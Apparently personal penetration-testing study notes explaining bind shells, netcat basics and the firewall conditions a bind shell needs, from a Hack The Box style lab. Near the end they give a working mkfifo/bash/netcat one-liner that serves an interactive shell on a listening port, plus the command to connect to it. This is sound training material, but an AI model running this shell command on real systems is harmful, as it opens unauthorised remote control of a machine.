- With a bind shell, the `target` system has a listener started and awaits a connection from a pentester's system (attack box).

![[bindshell.png]]

Here are some to consider:

- There would have to be a listener already started on the target.
- If there is no listener started, we would need to find a way to make this happen.
- Admins typically configure strict incoming firewall rules and NAT (with PAT implementation) on the edge of the network (public-facing), so we would need to be on the internal network already.
- Operating system firewalls (on Windows & Linux) will likely block most incoming connections that aren't associated with trusted network-based applications.

**Note**:- `Netcat` (`nc`) is considered our `Swiss-Army Knife` since it can function over TCP, UDP, and Unix sockets. It's capable of using IPv4 & IPv6, opening and listening on sockets, operating as a proxy, and even dealing with text input and output. We would use nc on the attack box as our `client`, and the target would be the `server`.

### Practicing with GNU Netcat

#### No. 1: Server - Target starting Netcat listener

```shell-session
Target@server:~$ nc -lvnp 7777

Listening on [0.0.0.0] (family 0, port 7777)
```

#### No.2: Client - Attack box connecting to target

```shell-session
Kage2519@htb[/htb]$ nc -nv 10.129.41.200 7777

Connection to 10.129.41.200 7777 port [tcp/*] succeeded!
```

This establishes a basic tcp connection and not a bind shell because we cannot interact with OS and file system. 

**Note**:- To serve a bind shell on the server-side, we will need to specify the `directory`, `shell`, `listener`, work with some `pipelines` and `input` & `output redirection` to ensure a shell to the system gets served .

#### No. 1: Served - Binding a Bash  shell to the TCP session

```shell-session
Target@server:~$ rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc -l 10.129.41.200 7777 > /tmp/f
```


#### No. 2: Client - Connecting to bind shell on target 

```shell-session
Kage2519@htb[/htb]$ nc -nv 10.129.41.200 7777

Target@server:~$  
```
